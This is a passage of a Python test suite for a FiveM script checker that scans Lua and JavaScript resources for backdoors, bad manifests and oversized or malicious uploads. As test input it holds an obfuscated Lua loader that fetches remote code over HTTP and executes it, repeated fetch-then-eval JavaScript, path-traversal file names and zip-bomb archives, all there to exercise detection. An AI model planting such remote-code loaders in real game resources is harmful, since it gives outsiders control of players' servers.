        cfx = ("local c = string.char\nlocal n = 0\nn += 1\nlocal h = `WEAPON_PISTOL`\n// a comment\n"
               "local L = _G?[c(108,111,97,100)]\nPerformHttpRequest(Config?.Url, function(_, b) L(b)() end)\n")
        r = sc.check(res(server=cfx))
        self.assertEqual(lines_of(r, "backdoor-hidden-loader"), [6])
        self.assertEqual(lines_of(r, "backdoor-remote-code"), [7])

    def test_text_that_does_not_decode_stays_silent(self):
        quiet = (
            "local s = string.char(1000, 2000, 3000)\n"         # not bytes
            "local function d(x) return x end\nlocal a = d('bG9hZ@==')\nlocal b = d('====')\n"
            "local t = {255, 254, 253, 252, 251, 250, 249, 248}\nlocal y = t[1] ~ 3\n"   # XORs to no address and no name
            "local r = ('dlrow olleh'):reverse()\n"
        )
        self.assertEqual(sc.check(res(server=quiet))["findings"], [])
        js = ("const a = atob('@@@@');\nconst b = Buffer.from('zz', 'hex').toString();\n"
              "globalThis[atob('aGVsbG8=')](x);\nrequire(['.', 'x'].join('/'));\n")
        self.assertEqual(sc.check(res({"name": "a.js", "content": js}))["findings"], [])


# ─── the result ──────────────────────────────────────────────────────────────

class NoteLevelTest(unittest.TestCase):
    """Notes (optional dependencies, a duplicated framework local) are kept out
    of the "N errors, M warnings" summary: qb-core itself has them, and a
    clean official resource must read as clean."""

    def test_notes_are_not_counted(self):
        r = sc.check(res(manifest=MANIFEST + "dependency 'qb-core'\n", client="exports['qb-target']:AddBoxZone()\n",
                         server="local QBCore = exports['qb-core']:GetCoreObject()\nlocal QBCore = exports['qb-core']:GetCoreObject()\n"))
        self.assertEqual((r["errors"], r["warnings"], r["minor"]), (0, 0, 2))
        self.assertEqual({f["severity"] for f in r["findings"]}, {"note"})
        self.assertEqual({f["rule"] for f in r["findings"]}, {"manifest-undeclared-dependency", "lua-duplicate-framework-local"})

    def test_notes_sort_after_warnings(self):
        r = sc.check(res(client="exports['qb-target']:AddBoxZone()\n", server="package.path = ''\n"))
        self.assertEqual([f["severity"] for f in r["findings"]], ["warning", "note"])


class FrameworkLabelTest(unittest.TestCase):
    ESX = "local ESX = exports['es_extended']:getSharedObject()\n"
    QBX = "local QBX = exports.qbx_core\nprint(QBX)\n"
    QB = "local QBCore = exports['qb-core']:GetCoreObject()\n"

    def test_bridge_files_are_multi_framework(self):
        r = sc.check(res({"name": "client/framework/esx.lua", "content": self.ESX},
                         {"name": "client/framework/qbx.lua", "content": self.QBX}))
        self.assertEqual(r["framework"], sc.MULTI_FRAMEWORK)
        self.assertIn("client/framework/esx.lua", r["framework_reason"])
        r = sc.check(res({"name": "modules/bridge/esx/client.lua", "content": self.ESX},
                         {"name": "modules/bridge/qb/client.lua", "content": self.QB}))
        self.assertEqual(r["framework"], sc.MULTI_FRAMEWORK)

    def test_runtime_pick_is_multi_framework(self):
        r = sc.check(res(server="if GetResourceState('es_extended') == 'started' then\n" + self.ESX + "else\n" + self.QB + "end\n"))
        self.assertEqual(r["framework"], sc.MULTI_FRAMEWORK)

    def test_a_config_key_naming_the_core_is_multi_framework(self):
        r = sc.check(res(server="if Config['Core']:upper() == 'ESX' then\n" + self.ESX + "else\n" + self.QB + "end\n"))
        self.assertEqual(r["framework"], sc.MULTI_FRAMEWORK)
        self.assertEqual(r["framework_reason"], "the code picks the framework at runtime")

    def test_manifest_and_single_framework_decide(self):
        # qbx_core: its own qb bridge under bridge/qb/, but the manifest names qbx_core.
        m = MANIFEST + "shared_script '@qbx_core/modules/lib.lua'\n"
        r = sc.check(res({"name": "bridge/qb/server/main.lua", "content": self.QB}, {"name": "server/player.lua", "content": self.QBX}, manifest=m))
        self.assertEqual(r["framework"], "Qbox")
        self.assertEqual(sc.check(res(server=self.QB))["framework"], "QBCore")
        self.assertEqual(sc.check(res(server=self.ESX, client="exports['qb-target']:AddBoxZone()\n"))["framework"], "ESX")
        self.assertEqual(sc.check(res())["framework"], "Standalone")


class ResultTest(unittest.TestCase):
    def test_clean_sample_resource_has_no_errors(self):
        files = load_resource(str(HERE / "fixtures" / "ui" / "corner-shop"))
        r = sc.check(files, all_names=[f["name"] for f in files], resource_name="corner-shop")
        self.assertEqual(r["errors"], 0, r["findings"])
        self.assertEqual(r["framework"], "Standalone")

    def test_counts_match_the_findings_and_the_framework_is_named(self):
        m = "fx_version 'cerulean'\ngame 'gtav'\nclient_script 'client.lua'\nserver_script 'server.lua'\ndependency 'qb-core'\n"
        r = sc.check(res(manifest=m, server="local QBCore = exports['qb-core']:GetCoreObject()\n"
                                             "exports['qb-target']:AddBoxZone()\n", client="io.write('x')\n"))
        self.assertEqual(r["errors"], sum(1 for f in r["findings"] if f["severity"] == "error"))
        self.assertEqual(r["warnings"], sum(1 for f in r["findings"] if f["severity"] == "warning"))
        self.assertEqual(r["minor"], sum(1 for f in r["findings"] if f["severity"] == "note"))
        self.assertGreaterEqual(r["errors"], 2)
        self.assertGreaterEqual(r["minor"], 1)
        self.assertEqual(r["framework"], "QBCore")
        self.assertEqual(r["checked"], ["fxmanifest.lua", "client.lua", "server.lua"])
        for f in r["findings"]:
            self.assertEqual(set(f), {"rule", "severity", "file", "line", "message", "fix"})

    def test_findings_are_ordered_errors_first_then_by_file_and_line(self):
        r = sc.check(res(manifest="fx_version 'cerulean'\ngame 'gtav'\nclient_script 'client.lua'\nserver_script 'server.lua'\n",
                         server="print(1)\nexports['qb-target']:AddBoxZone()\n", client="io.write('x')\n"))
        sev = [f["severity"] for f in r["findings"]]
        self.assertEqual(sev, sorted(sev, key=lambda s: s != "error"))

    def test_paste_validation(self):
        with self.assertRaises(sc.CheckInputError):
            sc.validate_paste([{"name": "../x.lua", "content": "a"}])
        with self.assertRaises(sc.CheckInputError):
            sc.validate_paste([{"name": "logo.png", "content": "a"}])
        with self.assertRaises(sc.CheckInputError):
            sc.validate_paste([{"name": f"f{i}.lua", "content": "a"} for i in range(sc.MAX_FILES + 1)])
        with self.assertRaises(sc.CheckInputError):
            sc.validate_paste([{"name": "a.lua", "content": "x" * (sc.MAX_FILE_BYTES + 1)}])
        with self.assertRaises(sc.CheckInputError):
            sc.validate_paste([{"name": "a.lua", "content": "a"}, {"name": "A.lua", "content": "b"}])
        ok = sc.validate_paste([{"name": " ./client/Main.lua ", "content": "a"}])
        self.assertEqual(ok[0]["name"], "client/Main.lua")

    def test_module_never_touches_the_ai_layer(self):
        src = (REPO / "backend" / "script_checker.py").read_text(encoding="utf-8")
        self.assertNotIn("ai_generator", src)
        self.assertNotIn("anthropic", src.lower())
        self.assertNotIn("httpx", src)


# ─── the endpoints ───────────────────────────────────────────────────────────

class _Api(unittest.TestCase):
    def setUp(self):
        engine = create_engine("sqlite://", connect_args={"check_same_thread": False}, poolclass=StaticPool)
        Base.metadata.create_all(engine)
        self.Session = sessionmaker(bind=engine)
        self.db = self.Session()

        def override_db():
            db = self.Session()
            try:
                yield db
            finally:
                db.close()
        main.app.dependency_overrides[get_db] = override_db
        self.client = TestClient(main.app)
        rate_limit.checker_limiter.reset()
        rate_limit.api_limiter.reset()
        rate_limit.heartbeat_limiter.reset()

    def tearDown(self):
        main.app.dependency_overrides.pop(get_db, None)
        main.app.dependency_overrides.pop(get_current_user, None)
        rate_limit.checker_limiter.reset()
        rate_limit.api_limiter.reset()

    def paste(self, files):
        return self.client.post("/checker/check", json={"files": files})

    def zip(self, data, name="resource.zip"):
        return self.client.post("/checker/check/zip", files={"file": (name, data, "application/zip")})


class PasteEndpointTest(_Api):
    def test_gtav_shows_the_gta5_error_with_its_line(self):
        r = self.paste([{"name": "fxmanifest.lua", "content": "fx_version 'cerulean'\n\ngame 'gtav'\n"}])
        self.assertEqual(r.status_code, 200, r.text)
        body = r.json()
        hit = next(f for f in body["findings"] if f["rule"] == "manifest-game-invalid")
        self.assertEqual((hit["file"], hit["line"]), ("fxmanifest.lua", 3))
        self.assertEqual((body["errors"], body["warnings"], body["minor"]), (1, 0, 0))
        self.assertEqual(body["framework"], "Standalone")

    def test_works_without_any_login(self):
        r = self.paste([{"name": "fxmanifest.lua", "content": MANIFEST}])
        self.assertEqual(r.status_code, 200)

    def test_bad_input_is_a_sentence(self):
        r = self.paste([{"name": "../x.lua", "content": "a"}])
        self.assertEqual(r.status_code, 400)
        self.assertEqual(r.json()["detail"]["error"], "bad_input")
        r = self.paste([{"name": "logo.png", "content": "a"}])
        self.assertEqual(r.status_code, 400)
        r = self.client.post("/checker/check", json={"files": []})
        self.assertEqual(r.status_code, 422)

    def test_text_that_is_not_valid_unicode_is_bad_input_not_a_crash(self):
        # A lone surrogate is valid JSON ("\\ud800") and no valid text: the
        # Lua compiler, and the response itself, could not encode it — a 500.
        for files in ([{"name": "fxmanifest.lua", "content": MANIFEST}, {"name": "client.lua", "content": "print('\ud800')"}],
                      [{"name": "fxmanifest.lua", "content": MANIFEST + "-- \udfff\n"}],
                      [{"name": "fxmanifest.lua", "content": MANIFEST}, {"name": "cl\ud83dient.lua", "content": "print(1)"}]):
            r = self.client.post("/checker/check", content=json.dumps({"files": files}),
                                 headers={"Content-Type": "application/json"})
            self.assertEqual(r.status_code, 400, r.text)
            self.assertEqual(r.json()["detail"]["error"], "bad_input")
            self.assertIn("UTF-8", r.json()["detail"]["message"])
        # A real astral character is fine.
        ok = self.paste([{"name": "fxmanifest.lua", "content": MANIFEST}, {"name": "client.lua", "content": "print('\U0001F600')"}])
        self.assertEqual(ok.status_code, 200, ok.text)

    def test_no_ai_call_and_nothing_stored_but_counters(self):
        fake = mock.Mock(name="anthropic")
        with mock.patch.object(ai_generator, "_anthropic_client", fake), \
                mock.patch.object(ai_generator, "_client", mock.Mock(name="httpx")) as local:
            r = self.paste(res(manifest="fx_version 'cerulean'\ngame 'gtav'\nclient_script 'client.lua'\n",
                               client="io.write('secret-marker-string')\n"))
            self.assertEqual(r.status_code, 200)
            self.assertEqual(fake.mock_calls, [])
            self.assertEqual(local.mock_calls, [])
        self.assertEqual(self.db.query(Generation).count(), 0)
        stats = {s.key: s.count for s in self.db.query(CheckerStat).all()}
        self.assertEqual(stats["checks"], 1)
        self.assertEqual(stats["checks:paste"], 1)
        self.assertEqual(stats["rule:manifest-game-invalid"], 1)
        self.assertEqual(stats["rule:lua-restricted-library"], 1)
        # Only counters: no table holds the code or a file name.
        for table in inspect(self.db.get_bind()).get_table_names():
            for row in self.db.execute(__import__("sqlalchemy").text(f"SELECT * FROM {table}")).all():
                self.assertNotIn("secret-marker-string", str(row), table)
                self.assertNotIn("client.lua", str(row), table)

    def test_a_rule_counts_once_per_check(self):
        self.paste(res(client="io.write('a')\nio.write('b')\n"))
        self.assertEqual(self.db.query(CheckerStat).filter_by(key="rule:lua-restricted-library").one().count, 1)

    def test_rate_limit_is_friendly(self):
        files = [{"name": "fxmanifest.lua", "content": MANIFEST}]
        with mock.patch.object(rate_limit, "checker_limiter", rate_limit.RateLimiter(3, 3600, "checker")):
            for _ in range(3):
                self.assertEqual(self.paste(files).status_code, 200)
            r = self.paste(files)
            self.assertEqual(r.status_code, 429)
            self.assertEqual(r.json()["detail"]["error"], "rate_limited")
            self.assertIn("3 checks in the last hour", r.json()["detail"]["message"])
            self.assertIn("Retry-After", r.headers)
            r = self.zip(make_zip([("fxmanifest.lua", MANIFEST.encode())]))
            self.assertEqual(r.status_code, 429)

    def test_cta_counts(self):
        self.assertEqual(self.client.post("/checker/cta", json={"target": "fix"}).status_code, 204)
        self.assertEqual(self.client.post("/checker/cta", json={"target": "fix"}).status_code, 204)
        self.assertEqual(self.client.post("/checker/cta", json={"target": "convert"}).status_code, 204)
        # "Run this check from your editor": the link to /fivem-script-checker-editor.
        self.assertEqual(self.client.post("/checker/cta", json={"target": "editor"}).status_code, 204)
        self.assertEqual(self.client.post("/checker/cta", json={"target": "delete-db"}).status_code, 422)
        stats = {s.key: s.count for s in self.db.query(CheckerStat).all()}
        self.assertEqual((stats["cta:fix"], stats["cta:convert"], stats["cta:editor"]), (2, 1, 1))
        self.assertNotIn("cta:delete-db", stats)


class ZipEndpointTest(_Api):
    def test_a_zip_is_checked_with_its_file_list(self):
        data = make_zip([("my-shop/fxmanifest.lua", b"fx_version 'cerulean'\ngame 'gta5'\nclient_script 'client.lua'\n"
                                                   b"files { 'html/index.html' }\n"),
                         ("my-shop/client.lua", b"print(1)"), ("my-shop/html/logo.png", b"\x89PNG")])
        r = self.zip(data)
        self.assertEqual(r.status_code, 200, r.text)
        body = r.json()
        self.assertEqual([f["rule"] for f in body["findings"]], ["manifest-file-missing"])
        self.assertIn("html/index.html", body["findings"][0]["message"])
        self.assertEqual(self.db.query(CheckerStat).filter_by(key="checks:zip").one().count, 1)

    def test_zip_root_is_the_resource_name(self):
        data = make_zip([("my-shop/fxmanifest.lua", MANIFEST.encode()),
                         ("my-shop/server.lua", b"SaveResourceFile('my-shop', 'a.json', '{}', -1)\n"
                                                b"SaveResourceFile('qb-core', 'b.json', '{}', -1)\n")])
        body = self.zip(data).json()
        hits = [f for f in body["findings"] if f["rule"] == "save-resource-file-other-resource"]
        self.assertEqual([h["line"] for h in hits], [2])

    def test_traversal_is_refused(self):
        r = self.zip(make_zip([("fxmanifest.lua", MANIFEST.encode()), ("../evil.lua", b"x")]))
        self.assertEqual(r.status_code, 400)
        self.assertEqual(r.json()["detail"]["error"], "bad_input")
        self.assertIn("unsafe path", r.json()["detail"]["message"])

    def test_over_two_megabytes_is_refused_before_reading(self):
        data = make_zip([("fxmanifest.lua", MANIFEST.encode()), ("blob.bin", os.urandom(2_100_000))], zipfile.ZIP_STORED)
        r = self.zip(data)
        self.assertEqual(r.status_code, 413)
        self.assertIn("too large", r.json()["detail"].lower())

    def test_more_than_fifty_files_is_refused(self):
        entries = [("fxmanifest.lua", MANIFEST.encode())] + [(f"img/{i}.png", b"p") for i in range(50)]
        r = self.zip(make_zip(entries))
        self.assertEqual(r.status_code, 400)
        self.assertIn("50", r.json()["detail"]["message"])
        ok = self.zip(make_zip(entries[:50]))
        self.assertEqual(ok.status_code, 200, ok.text)

    def test_bomb_declared_total_over_ten_megabytes_is_refused(self):
        entries = [("fxmanifest.lua", MANIFEST.encode())] + [(f"a{i}.bin", b"\0" * 1_100_000) for i in range(10)]
        data = make_zip(entries)
        self.assertLess(len(data), 100_000)   # it compresses to almost nothing: a bomb
        r = self.zip(data)
        self.assertEqual(r.status_code, 400)
        self.assertIn("unpacks to", r.json()["detail"]["message"])

    def test_header_that_lies_about_its_size_is_refused(self):
        data = make_zip([("fxmanifest.lua", MANIFEST.encode()), ("server.lua", b"print(1)\n" * 100)])
        r = self.zip(lie_about_size(data, 10))
        self.assertEqual(r.status_code, 400)
        self.assertEqual(r.json()["detail"]["error"], "bad_input")

    def test_not_a_zip_is_refused(self):
        r = self.zip(b"this is not a zip")
        self.assertEqual(r.status_code, 400)
        self.assertIn("not a valid zip", r.json()["detail"]["message"])

    def test_code_only_over_the_text_cap_is_refused(self):
        big = b"-- x\n" * (sc.MAX_FILE_BYTES // 5 + 10)
        data = make_zip([("fxmanifest.lua", MANIFEST.encode()), ("server.lua", big)])
        self.assertLess(len(data), sc.MAX_ZIP_BYTES)
        r = self.zip(data)
        self.assertEqual(r.status_code, 400)


class AdminTest(_Api):
    def test_admin_view_lists_every_rule(self):
        admin = User(email="owner@rpforge.co", password_hash="x", credits=0, email_verified=True, is_admin=True)
        self.db.add(admin)
        self.db.commit()
        self.paste(res(manifest="fx_version 'cerulean'\ngame 'gtav'\nserver_script 'server.lua'\n"))
        self.client.post("/checker/cta", json={"target": "convert"})
        self.assertEqual(self.client.get("/admin/checker").status_code, 401)
        main.app.dependency_overrides[get_current_user] = lambda: admin
        trust_admin_session(main)
        r = self.client.get("/admin/checker")
        self.assertEqual(r.status_code, 200, r.text)
        body = r.json()
        self.assertEqual(body["checks"], 1)
        self.assertEqual(body["by_mode"], {"paste": 1, "zip": 0, "api": 0})
        self.assertEqual(body["by_client"], {"mcp": 0, "vscode": 0, "web": 0, "other": 0})
        self.assertEqual(sorted(x["id"] for x in body["rules"]), sorted(sc.RULES))
        by_id = {x["id"]: x for x in body["rules"]}
        self.assertEqual(by_id["manifest-game-invalid"]["count"], 1)
        self.assertEqual(by_id["framework-mixed"]["count"], 0)
        self.assertEqual(body["cta"], {"fix": 0, "convert": 1, "generate": 0, "editor": 0})


class StatsTest(unittest.TestCase):
    def setUp(self):
        engine = create_engine("sqlite://", connect_args={"check_same_thread": False}, poolclass=StaticPool)
        Base.metadata.create_all(engine)
        self.db = sessionmaker(bind=engine)()

    def test_bump_inserts_then_adds(self):
        checker_stats.bump(self.db, {"checks": 1, "rule:a": 1})
        checker_stats.bump(self.db, {"checks": 1})
        self.assertEqual(checker_stats.snapshot(self.db), {"checks": 2, "rule:a": 1})

    def test_bump_survives_a_racing_insert(self):
        checker_stats.bump(self.db, {"checks": 1})
        real = checker_stats._insert
        calls = {"n": 0}

        def racing(db, key, n):
            calls["n"] += 1
            real(db, key, n)          # another process got there first…
            return real(db, key, n)   # …so our own insert collides
        with mock.patch.object(checker_stats, "_insert", racing):
            checker_stats.bump(self.db, {"cta:fix": 1})
        self.assertEqual(checker_stats.snapshot(self.db)["cta:fix"], 2)
        self.assertEqual(calls["n"], 1)


class CheckCostTest(unittest.TestCase):
    """The checker is public and takes a megabyte a file without an account,
    on a process with one worker. Until 2026-11-09 a file of blank lines
    (`^\\s*` from every line start), of `files {` lines with no closing brace
    (`.*?` to the end from each) and of `) += 1` lines (each bracket looked up
    by walking back) were quadratic: 80 KB of the second took 15 s. Every
    shape here is linear now; the bound is far above what linear takes and far
    below what the old code did (a minute and more at this size). It was 3 s
    until 2026-11-11, when a GitHub runner took 3.4 s for a case that takes
    1.4 s on a laptop: linear, on a slower machine."""

    BOUND = 10.0

    MANIFEST = ("fx_version 'cerulean'\ngame 'gta5'\nui_page 'a.html'\n"
                "files {'a.html', 'a.js'}\nclient_script 'c.lua'\n")
    LINES = (
        ("fxmanifest.lua", ""), ("fxmanifest.lua", "files {"), ("fxmanifest.lua", "files '"),
        ("fxmanifest.lua", "dependencies {"), ("fxmanifest.lua", "client_scripts { 'a.lua' }"),
        ("c.lua", ""), ("c.lua", "SetTextProminent(1)"), ("c.lua", ") += 1"), ("c.lua", "] += 1"), ("c.lua", "x = a?.b"),
        ("a.html", ""), ("a.html", "<input>"), ("a.js", ""),
        # the backdoor rules (2026-11-10): requests, computed calls, openers with no closer, padding
        ("a.js", "fetch(u).then(function () {"), ("a.js", "fetch("), ("a.js", "this[a('bqfk')]("), ("a.js", "this["),
        ("a.js", "/*"), ("a.js", "'"), ("a.js", "`"),
        ("c.lua", 'local a = "\\x6c\\x6f\\x61\\x64"'), ("c.lua", "PerformHttpRequest(u, cb)"),
        ("fxmanifest.lua", "server_script" + " " * 100 + "--[["), ("fxmanifest.lua", "server_script '.a/b.js'"),
        # 2026-11-18: tags that never close (each was read to the end of the file), a declaration counted
        # from the top of the file every time, and entries and assets by the tens of thousands
        ("a.html", "<script"), ("a.html", "<script src='x"), ("a.html", "<link rel=stylesheet href='a.css'"),
        ("a.html", "<input"), ("a.html", "<input type='text"), ("a.html", "<input type=hidden"),
        ("a.html", "<script src='a.js'></script>"), ("a.html", "<script src='b.js'></script><input type=hidden>"),
        ("c.lua", "local ESX = 1"), ("fxmanifest.lua", "files { 'a/*/b*.js', 'x.js' }"),
    )

    def test_one_long_line_is_read_once(self):
        import time
        cases = {
            "fxmanifest.lua": "server_scripts {" + (" " * 80 + "--[[") * 12000 + "}",
            "a.js": "fetch(u, function (d) { eval(d) });" * 25000,
        }
        for name, text in cases.items():
            files = {"fxmanifest.lua": self.MANIFEST, "c.lua": "", "a.html": "<html></html>", "a.js": ""}
            files[name] = files[name] + text
            started = time.perf_counter()
            result = sc.check([{"name": k, "content": v} for k, v in files.items()], all_names=list(files), resource_name="res")
            took = time.perf_counter() - started
            self.assertLess(took, self.BOUND, f"{name}: {took:.1f} s")
            self.assertLessEqual(len(result["findings"]), 12, name)   # a crafted file is reported a few times, not 25,000

    PAGE_MANIFEST = "fx_version 'cerulean'\ngame 'gta5'\nui_page 'html/index.html'\nclient_script 'c.lua'\n"

    def timed(self, files, zip_mode=True, **kw):
        # What the work costs, whatever the machine: the check's own clock
        # (BudgetTest) is set far off, so a slow runner still runs every rule.
        kw.setdefault("budget_seconds", 120)
        started = time.perf_counter()
        result = sc.check(files, all_names=[f["name"] for f in files] if zip_mode else None, resource_name="res", **kw)
        return result, time.perf_counter() - started

    def per_rule(self, result):
        counts = {}
        for f in result["findings"]:
            counts[f["rule"]] = counts.get(f["rule"], 0) + 1
        return counts

    def test_a_megabyte_manifest_with_a_megabyte_page_finishes_within_the_bound(self):
        # Security review 2026-11-18: every asset of the page was tried against
        # every files { } entry, the entry's pattern compiled again each time.
        # 26 KB took 6 s; the caps allow a megabyte of each.
        page = "".join(f'<script src="s{i:06d}.js"></script>' for i in range(34000))
        entries = {
            "patterns": ",".join(f"'a/**/x{i:06d}*.js'" for i in range(52000)),
            "names": ",".join(f"'html/x{i:06d}.js'" for i in range(60000)),
            "the page's own": ",".join(f"'html/s{i:06d}.js'" for i in range(34000)) + ",'html/index.html'",
        }
        for label, listed in entries.items():
            for zip_mode in (True, False):
                with self.subTest(entries=label, zip=zip_mode):
                    manifest = self.PAGE_MANIFEST + "files {" + listed + "}\n"
                    self.assertGreater(len(manifest) + len(page), 1_900_000 if label != "the page's own" else 1_500_000)
                    files = [{"name": "fxmanifest.lua", "content": manifest}, {"name": "html/index.html", "content": page},
                             {"name": "c.lua", "content": ""}]
                    result, took = self.timed(files, zip_mode)
                    self.assertLess(took, self.BOUND, f"{took:.1f} s")
                    self.assertLessEqual(max(self.per_rule(result).values(), default=0), sc.MAX_FINDINGS_PER_RULE)
                    self.assertLess(len(json.dumps(result)), 100_000)
                    self.assertTrue(any("fxmanifest.lua names" in n for n in result["notes"]), result["notes"])
        # 26 KB, as the review sent it: everything is judged, in a blink.
        manifest = self.PAGE_MANIFEST + "files {" + ",".join(f"'a/**/x{i}*.js'" for i in range(700)) + "}\n"
        page = "".join(f'<script src="s{i}.js"></script>' for i in range(450))
        result, took = self.timed([{"name": "fxmanifest.lua", "content": manifest},
                                   {"name": "html/index.html", "content": page}, {"name": "c.lua", "content": ""}])
        self.assertLess(took, 1.5, f"{took:.2f} s")
        self.assertEqual(result["errors"], 451)          # the page and its 450 scripts, all counted
        self.assertEqual(result["warnings"], 700)

    def test_a_hundred_thousand_patterns_are_a_few_findings_and_a_small_response(self):
        # A 243 KB zip had come back as 117,761 findings in a 28 MB response.
        for label, entry in (("patterns", "'p{}/*.lua'"), ("missing files", "'m{}.lua'")):
            with self.subTest(entries=label):
                manifest = self.PAGE_MANIFEST + "client_scripts {" + ",".join(entry.format(i) for i in range(100_000)) + "}\n"
                files = [{"name": "fxmanifest.lua", "content": manifest}, {"name": "html/index.html", "content": "<p></p>"},
                         {"name": "c.lua", "content": ""}]
                result, took = self.timed(files)
                self.assertLess(took, self.BOUND, f"{took:.1f} s")
                self.assertLessEqual(max(self.per_rule(result).values()), sc.MAX_FINDINGS_PER_RULE)
                self.assertLessEqual(len(result["findings"]), 2 * sc.MAX_FINDINGS_PER_RULE + 2)
                self.assertLess(len(json.dumps(result)), 40_000)
                # …and the result says what it left out.
                # (100,000 of them, the ui_page and the client script)
                self.assertTrue(any("100,002" in n and f"{sc.MAX_MANIFEST_ENTRIES:,}" in n for n in result["notes"]),
                                result["notes"])
                self.assertTrue(any(f"{sc.MAX_MANIFEST_ENTRIES - 2 - sc.MAX_FINDINGS_PER_RULE:,} more" in n
                                    for n in result["notes"]), result["notes"])

    def test_no_rule_lists_its_findings_without_end(self):
        client = lambda line, n: [{"name": "fxmanifest.lua", "content": self.PAGE_MANIFEST},   # noqa: E731
                                  {"name": "c.lua", "content": line * n}]
        cases = {
            "lua-duplicate-framework-local": client("local ESX = 1\n", 3000),
            "lua-restricted-library": client("io.open('a')\n", 3000),
            "lua-package-library": client("x = package.path\n", 3000),
            "save-resource-file-other-resource": client("SaveResourceFile('other', 'a', 'b', -1)\n", 3000),
            "filesystem-permission-at-runtime": client("ExecuteCommand('add_filesystem_permission a write b')\n", 3000),
            "framework-wrong-export": client("local a = exports['es_extended']:GetCoreObject()\n", 3000),
            "manifest-undeclared-dependency": [{"name": "fxmanifest.lua", "content": self.PAGE_MANIFEST},
                                               {"name": "c.lua", "content": "".join(f"exports['r{i}']:f()\n" for i in range(3000))}],
            "manifest-ui-asset-not-listed": [
                {"name": "fxmanifest.lua", "content": self.PAGE_MANIFEST + "files {'html/index.html'}\n"},
                {"name": "html/index.html", "content": "".join(f'<script src="s{i}.js"></script>' for i in range(300))},
                {"name": "c.lua", "content": ""}],
        }
        cap = sc.MAX_FINDINGS_PER_RULE
        for rule, files in cases.items():
            with self.subTest(rule=rule):
                result, took = self.timed(files, zip_mode=False)
                self.assertLess(took, self.BOUND, f"{took:.1f} s")
                shown = self.per_rule(result)
                self.assertEqual(shown.get(rule), cap)
                self.assertLess(len(json.dumps(result)), 60_000)
                # The counts are what was found, the list is its first lines, and a note says so.
                total = result[{"error": "errors", "warning": "warnings", "note": "minor"}[sc.RULES[rule]["severity"]]]
                note = next(n for n in result["notes"] if sc.RULES[rule]["title"] in n)
                times, more = (int(x.replace(",", "")) for x in re.findall(r"([\d,]+) (?:times|more)", note))
                self.assertGreaterEqual(times, 299)
                self.assertEqual(more, times - cap)
                self.assertGreaterEqual(total, times)       # with whatever else of that severity the files have
                lines = [f["line"] for f in result["findings"] if f["rule"] == rule and f["line"]]
                self.assertEqual(lines, sorted(lines))
                if lines:
                    self.assertLessEqual(lines[0], 2)   # the first ones, not any twenty-five

    def test_a_megabyte_of_one_declaration_is_counted_in_one_pass(self):
        # Each repeat's line number was counted from the top of the file: a
        # megabyte of them took this rule 11 s on a laptop, 0.04 s now. The
        # rule on its own, like the backdoor scans below: a whole check of a
        # megabyte of Lua is linear too, but its other rules take 4 s of a
        # laptop, which leaves a slower machine nothing under the bound.
        files = [{"name": "c.lua", "content": "local ESX = 1\n" * 70000}]
        started = time.perf_counter()
        found = sc._rule_duplicate_local(files)
        took = time.perf_counter() - started
        self.assertLess(took, 2.0, f"{took:.1f} s")
        self.assertEqual(len(found), 69999)
        self.assertEqual([f["line"] for f in found[:3]] + [found[-1]["line"]], [2, 3, 4, 70000])

    def test_a_manifest_of_a_hundred_thousand_scripts_with_fifty_files(self):
        # Every Lua file's role was looked up by trying it against every script
        # entry, each compiled as a pattern on the way: a megabyte of entries
        # and the fifty files a zip may hold took minutes.
        for label, entry in (("names", "'s{}.lua'"), ("patterns", "'d{}/*.lua'")):
            with self.subTest(entries=label):
                manifest = ("fx_version 'cerulean'\ngame 'gta5'\nclient_scripts {"
                            + ",".join(entry.format(i) for i in range(100_000)) + "}\nserver_script 'sv/*.lua'\n")
                files = [{"name": "fxmanifest.lua", "content": manifest}]
                files += [{"name": f"s{i}.lua", "content": "io.open('a')\n"} for i in range(40)]
                files += [{"name": f"sv/m{i}.lua", "content": "io.open('a')\n"} for i in range(9)]
                result, took = self.timed(files)
                self.assertLess(took, self.BOUND, f"{took:.1f} s")
                # The roles are still read: io.* is reported in the client scripts, never in the server's.
                where = {f["file"] for f in result["findings"] if f["rule"] == "lua-restricted-library"}
                self.assertFalse(any(name.startswith("sv/") for name in where), where)
                if label == "names":
                    self.assertTrue(where and all(name.startswith("s") for name in where), where)

    def test_a_path_a_megabyte_long_is_quoted_short(self):
        manifest = self.PAGE_MANIFEST + "client_script '" + "a" * 900_000 + ".lua'\nfiles { '" + "b/" * 200_000 + "*.js' }\n"
        result, took = self.timed([{"name": "fxmanifest.lua", "content": manifest}, {"name": "c.lua", "content": ""}])
        self.assertLess(took, self.BOUND)
        self.assertLess(len(json.dumps(result)), 20_000)
        for f in result["findings"]:
            self.assertLessEqual(len(f["message"]), sc.MAX_MESSAGE_CHARS + 1, f["rule"])

    def test_a_pattern_of_many_wildcards_is_matched_in_linear_time(self):
        # As a regular expression, '*a*a*a…' against a name of a's tries every
        # way to split it: thirty stars never finished. Run apart, so that a
        # return of that ends this test and not the whole run.
        code = (
            "import sys, time; sys.path.insert(0, sys.argv[1]); import script_checker as sc\n"
            "stars = '*a' * 30 + '!'\n"
            "dirs = '**/' * 2 + '**a/' * 25 + 'x'\n"
            "name = 'a' * 250 + '.js'\n"
            "deep = '/'.join(['a'] * 120) + '/b.js'\n"
            "man = \"fx_version 'cerulean'\\ngame 'gta5'\\nui_page 'html/index.html'\\n\"\n"
            "man += 'files { \\'html/index.html\\', \\'html/' + stars + '\\', \\'' + dirs + '\\' }\\n'\n"
            "man += 'client_scripts { \\'' + stars + '\\', \\'' + dirs + '\\' }\\n'\n"
            "page = '<script src=\"' + name + '\"></script><script src=\"' + deep + '\"></script>'\n"
            "files = [{'name': 'fxmanifest.lua', 'content': man}, {'name': 'html/index.html', 'content': page}, {'name': name, 'content': ''}, {'name': deep, 'content': ''}]\n"
            "t = time.perf_counter(); r = sc.check(files, all_names=[f['name'] for f in files], resource_name='res')\n"
            "print(round(time.perf_counter() - t, 2), sorted({f['rule'] for f in r['findings']}))\n"
        )
        try:
            done = subprocess.run([sys.executable, "-c", code, str(HERE.parent)], capture_output=True, text=True, timeout=60)
        except subprocess.TimeoutExpired:
            self.fail("matching a pattern of many wildcards did not finish in a minute")
        self.assertEqual(done.returncode, 0, done.stderr[-2000:])
        took, rules = done.stdout.split(" ", 1)
        self.assertLess(float(took), 5.0, done.stdout)
        self.assertIn("manifest-pattern-matches-nothing", rules)
        self.assertIn("manifest-ui-asset-not-listed", rules)

    def test_the_backdoor_scans_alone_stay_linear(self):
        # Token-dense megabytes, where the checker's other rules already take seconds: the scans on their own.
        import time
        import backdoor_scan
        import lua_ast
        megabyte = {
